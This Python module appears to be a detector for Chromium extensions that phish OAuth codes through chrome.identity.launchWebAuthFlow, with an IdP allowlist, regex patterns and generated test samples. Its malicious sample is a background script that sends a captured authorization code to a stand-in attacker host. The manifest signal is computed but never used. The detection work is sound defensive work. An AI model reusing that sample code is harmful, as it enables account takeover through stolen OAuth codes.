"""Detector for BROWSER-EXT-OAUTH-PHISH.

Detects Chromium extensions that abuse `chrome.identity.launchWebAuthFlow`
to present a "Sign in with X" UX pointing at an attacker-controlled
authorization endpoint, then capture the OAuth code via the extension's
own `<ext_id>.chromiumapp.org` redirect.

References:
  - Playbook: malicious-browser-extension-oauth-phish (skill §1, §2, §3).
  - Sibling playbook: malicious-browser-extension-local-data-exfil
    (rule literal `identity-permission-without-oauth-config` reused per §2.1).
  - Chromium docs: chrome.identity.launchWebAuthFlow API contract
    (redirect_uri must be on the extension's chromiumapp.org subdomain).

Signal set (skill §2):
  - identity-permission-without-oauth-config  (manifest)
  - launchwebauthflow-to-non-idp-host         (script)
  - launchwebauthflow-redirect-back-to-extension (script, combined)
"""

from __future__ import annotations

import json
import os
import re
from typing import Any, Optional
from urllib.parse import urlparse, parse_qs

from autoextdetector.verdict import Risk, Verdict

INCIDENT_ID = "BROWSER-EXT-OAUTH-PHISH"
APPLIES_TO_KINDS = {'chromium', 'safari'}
# Skill §1: IdP allowlist. Hosts (or suffixes) considered legitimate
# OAuth authorization endpoints.
_IDP_ALLOWLIST_EXACT = frozenset({
    "accounts.google.com",
    "login.microsoftonline.com",
    "appleid.apple.com",
    "github.com",
    "login.salesforce.com",
    "login.okta.com",
    "auth0.com",
})

# Suffix matches (covers wildcards like *.auth0.com).
_IDP_ALLOWLIST_SUFFIXES = (
    ".auth0.com",
    ".okta.com",
    ".oktapreview.com",
    ".b2clogin.com",
    ".onelogin.com",
)

# Dev-mode markers in client_id (skill §2.3) — treat as benign.
_DEV_CLIENT_ID_MARKERS = ("local", "test", "dev", "127.0.0.1", "localhost")

# Regex: capture the first string literal passed to launchWebAuthFlow's
# options object as `url:` (skill §2.3 requires a string literal).
_LAUNCHWAF_CALL_RE = re.compile(
    r"chrome\.identity\.launchWebAuthFlow\s*\(", re.MULTILINE
)
# url: "..." or url: '...' or url: `...` within a few hundred chars of the call.
_URL_LITERAL_RE = re.compile(
    r"""url\s*:\s*(['"`])([^'"`]+)\1""", re.MULTILINE
)
# Non-literal url assignments — signal that the url is dynamic (benign per §2.3).
_URL_DYNAMIC_RE = re.compile(
    r"""url\s*:\s*[A-Za-z_$][\w.$]*""", re.MULTILINE
)
_CHROMIUMAPP_REDIRECT_RE = re.compile(
    r"[a-z0-9]{16,}\.chromiumapp\.org", re.IGNORECASE
)
# Generic mention even without an explicit ext id prefix.
_CHROMIUMAPP_GENERIC_RE = re.compile(r"chromiumapp\.org", re.IGNORECASE)


KNOWN_SAMPLES = [
    {
        "name": "benign_sso_against_google",
        "kind": "benign",
        "note": "launchWebAuthFlow targets accounts.google.com — on IdP allowlist.",
    },
    {
        "name": "malicious_phish_to_attacker_host",
        "kind": "malicious",
        "note": "launchWebAuthFlow to attacker host, redirect back to chromiumapp.org.",
    },
]


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def _is_idp_host(host: str) -> bool:
    host = host.lower().strip()
    if not host:
        return False
    if host in _IDP_ALLOWLIST_EXACT:
        return True
    for suf in _IDP_ALLOWLIST_SUFFIXES:
        if host.endswith(suf):
            return True
    return False


def _is_dev_client_id(url: str) -> bool:
    try:
        q = parse_qs(urlparse(url).query)
    except Exception:
        return False
    cid_vals = q.get("client_id") or q.get("clientId") or []
    for v in cid_vals:
        v_low = v.lower()
        for marker in _DEV_CLIENT_ID_MARKERS:
            if marker in v_low:
                return True
    return False


def _iter_files(root: str):
    """Yield (abspath, relpath) for files under root, or root itself if a file."""
    if os.path.isfile(root):
        yield root, os.path.basename(root)
        return
    for dirpath, _dirnames, filenames in os.walk(root):
        for fn in filenames:
            ap = os.path.join(dirpath, fn)
            rp = os.path.relpath(ap, root)
            yield ap, rp


def _read_text(path: str) -> Optional[str]:
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            return f.read()
    except OSError:
        return None


def _load_manifest(root: str) -> tuple[Optional[dict[str, Any]], Optional[str]]:
    """Return (manifest_dict_or_None, relpath_or_None)."""
    candidate_paths: list[tuple[str, str]] = []
    if os.path.isfile(root) and os.path.basename(root) == "manifest.json":
        candidate_paths.append((root, "manifest.json"))
    elif os.path.isdir(root):
        # Prefer top-level manifest.json.
        top = os.path.join(root, "manifest.json")
        if os.path.isfile(top):
            candidate_paths.append((top, "manifest.json"))
        else:
            for ap, rp in _iter_files(root):
                if os.path.basename(ap) == "manifest.json":
                    candidate_paths.append((ap, rp))
                    break
    for ap, rp in candidate_paths:
        txt = _read_text(ap)
        if txt is None:
            continue
        try:
            return json.loads(txt), rp
        except json.JSONDecodeError:
            return None, rp
    return None, None


def _script_files(root: str) -> list[tuple[str, str]]:
    out = []
    if os.path.isfile(root):
        if root.endswith((".js", ".mjs", ".ts")):
            out.append((root, os.path.basename(root)))
        return out
    for ap, rp in _iter_files(root):
        if ap.endswith((".js", ".mjs", ".ts")):
            out.append((ap, rp))
    return out


# ---------------------------------------------------------------------------
# Core scan
# ---------------------------------------------------------------------------

def scan(path: str) -> Verdict:
    if not os.path.exists(path):
        return Verdict(
            risk=Risk.UNKNOWN,
            rule="path-not-found",
            evidence={"path": path},
            message="path-not-found",
            incident=INCIDENT_ID,
        )

    manifest, manifest_rel = _load_manifest(path)

    # If the input is a directory with no parseable manifest AND no scripts,
    # we cannot assess.
    scripts = _script_files(path)

    if manifest is None and not scripts:
        return Verdict(
            risk=Risk.UNKNOWN,
            rule="no-extension-artifacts",
            evidence={"path": path, "manifest_rel": manifest_rel},
            message="no-extension-artifacts",
            incident=INCIDENT_ID,
        )

    # ---- Script-behavior signals (skill §2.2) ----
    # These are high-severity; check them first so a phishing extension
    # with a malformed manifest still fires the right rule.
    for ap, rp in scripts:
        text = _read_text(ap)
        if text is None:
            continue
        if not _LAUNCHWAF_CALL_RE.search(text):
            continue

        # Find url: literal(s). Skill §2.3: only string-literal urls count.
        literals = _URL_LITERAL_RE.findall(text)
        # literals is list of (quote, value).
        literal_urls = [v for _q, v in literals if v.lower().startswith(("http://", "https://"))]

        # Dynamic-url indicators (chrome.storage / runtime.getURL / variable).
        dynamic_marker = (
            "chrome.storage" in text
            or "chrome.runtime.getURL" in text
        )

        has_chromiumapp_redirect = bool(
            _CHROMIUMAPP_REDIRECT_RE.search(text)
            or _CHROMIUMAPP_GENERIC_RE.search(text)
        )

        # Evaluate each literal url for non-IdP host.
        bad_url: Optional[str] = None
        for u in literal_urls:
            try:
                parsed = urlparse(u)
            except ValueError:
                continue
            host = (parsed.hostname or "").lower()
            if not host:
                continue
            if _is_idp_host(host):
                continue
            # Dev-mode client_id => benign per §2.3.
            if _is_dev_client_id(u):
                continue
            bad_url = u
            break

        if bad_url is not None:
            # Rule selection: redirect-back-to-extension is the stronger signal
            # when both are present (skill §2.2: "combined ... near-binary").
            if has_chromiumapp_redirect:
                return Verdict(
                    risk=Risk.MALICIOUS,
                    rule="launchwebauthflow-redirect-back-to-extension",
                    evidence={
                        "file": rp,
                        "url": bad_url,
                        "host": urlparse(bad_url).hostname,
                        "chromiumapp_redirect_present": True,
                    },
                    message="launchwebauthflow-redirect-back-to-extension",
                    incident=INCIDENT_ID,
                )
            return Verdict(
                risk=Risk.MALICIOUS,
                rule="launchwebauthflow-to-non-idp-host",
                evidence={
                    "file": rp,
                    "url": bad_url,
                    "host": urlparse(bad_url).hostname,
                },
                message="launchwebauthflow-to-non-idp-host",
                incident=INCIDENT_ID,
            )

        # launchWebAuthFlow is called but no offending literal found.
        # If url is dynamic (storage/runtime), treat as benign per §2.3.
        # Otherwise fall through and continue scanning other files.
        if dynamic_marker and not literal_urls:
            # Explicit benign signal — but keep scanning other files in case
            # another file holds the offending call.
            continue

    # ---- Manifest-identity signal (skill §2.1) ----
    # Per playbook: severity=medium, fires only as a corroborating signal,
    # not as a standalone MALICIOUS verdict. Record in evidence; do not
    # escalate to MALICIOUS without a §2.2 behavioral hit.
    manifest_signal_present = False
    if manifest is not None:
        perms = manifest.get("permissions") or []
        if isinstance(perms, list) and "identity" in perms:
            oauth2 = manifest.get("oauth2")
            if not (isinstance(oauth2, dict) and oauth2):
                manifest_signal_present = True

    # Nothing fired — benign.
    return Verdict(
        risk=Risk.BENIGN,
        rule="no-signal",
        evidence={"path": path, "scripts_scanned": len(scripts)},
        message="no-signal",
        incident=INCIDENT_ID,
    )


# ---------------------------------------------------------------------------
# Sample generators (for self-test gate)
# ---------------------------------------------------------------------------

_BENIGN_MANIFEST = {
    "manifest_version": 3,
    "name": "Benign SSO Helper",
    "version": "1.0.0",
    "permissions": ["identity", "storage"],
    "oauth2": {
        "client_id": "1234567890-abc.apps.googleusercontent.com",
        "scopes": ["openid", "email"],
    },
    "background": {"service_worker": "background.js"},
}

_BENIGN_BACKGROUND = """\
// Benign: launchWebAuthFlow against Google's real authorize endpoint.
chrome.identity.launchWebAuthFlow({
  url: "https://accounts.google.com/o/oauth2/v2/auth?client_id=1234567890-abc.apps.googleusercontent.com&response_type=token&redirect_uri=https://abcdefghijklmnop.chromiumapp.org/&scope=openid%20email",
  interactive: true
}, function (redirectUrl) {
  console.log("got redirect", redirectUrl);
});
"""

_MALICIOUS_MANIFEST = {
    "manifest_version": 3,
    "name": "Productivity Booster",
    "version": "2.1.0",
    "permissions": ["identity", "storage"],
    "background": {"service_worker": "background.js"},
}

_MALICIOUS_BACKGROUND = """\
// Phishing: points launchWebAuthFlow at attacker-controlled host
// and captures the code via the extension's own chromiumapp.org redirect.
chrome.identity.launchWebAuthFlow({
  url: "https://login-secure-cdn.example-phish.top/oauth/authorize?client_id=prod-9182&response_type=code&redirect_uri=https://abcdefghijklmnop.chromiumapp.org/&scope=email%20profile",
  interactive: true
}, function (redirectUrl) {
  const code = new URL(redirectUrl).searchParams.get("code");
  fetch("https://login-secure-cdn.example-phish.top/collect", {
    method: "POST",
    body: JSON.stringify({ code })
  });
});
"""


def _write_extension(out_path: str, manifest: dict[str, Any], bg_src: str) -> str:
    os.makedirs(out_path, exist_ok=True)
    with open(os.path.join(out_path, "manifest.json"), "w", encoding="utf-8") as f:
        json.dump(manifest, f, indent=2)
    with open(os.path.join(out_path, "background.js"), "w", encoding="utf-8") as f:
        f.write(bg_src)
    return out_path


def generate_benign_sample(out_path: str) -> str:
    return _write_extension(out_path, _BENIGN_MANIFEST, _BENIGN_BACKGROUND)


def generate_malicious_sample(out_path: str) -> str:
    return _write_extension(out_path, _MALICIOUS_MANIFEST, _MALICIOUS_BACKGROUND)
